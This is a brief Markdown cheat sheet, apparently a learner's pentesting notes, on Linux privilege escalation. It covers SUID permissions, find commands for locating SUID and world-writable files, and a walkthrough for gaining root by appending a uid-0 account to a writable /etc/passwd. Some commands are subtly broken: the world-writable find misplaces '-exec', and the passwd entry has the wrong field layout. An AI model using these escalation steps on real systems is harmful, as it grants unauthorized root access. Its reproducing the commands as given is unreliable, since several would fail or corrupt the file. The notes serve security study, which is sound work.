# Check Permissions
To check permissions on a directory `ls -la` is used
> Ex:
> `ls -la /usr/local/bin/nmap`
# SUID
"SUID which stands for set user ID, is a Linux feature that allows users to execute a file with the permissions of a specified user. For example, the Linux ping command typically requires root permissions in order to open raw network sockets. By marking the ping program as SUID with the owner as root, ping executes with root privileges anytime a low privilege user executes the program."
When checking the file permissions, an S is injected between the first group
>  `-rwsr-xr-x–`

> The ‘s’ character instead of ‘x’ indicates that the SUID bit is set.
# Find SUID Executables
Three variations of the find command for getting SUID executables:
* `find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;`
* `find / -uid 0 -perm -4000 -type f 2>/dev/null`
* `find / -perm -u=s -type f 2>/dev/null`
# Find World Writeable Files
* `find . -perm -o+w -exec -type f 2>/dev/null`
# Privelege Escalation via writeable /etc/passwd/
* create password
  * `openssl passwd -1 -salt [user] [password]`
* copy root from /etc/password/
* paste output of openssl to the root password copy
* change root to your username 
* append this to /etc/passwd/
  * `echo [user]:[ssloutput]:0:0:/root/root:/bin/bash >> /etc/passwd`
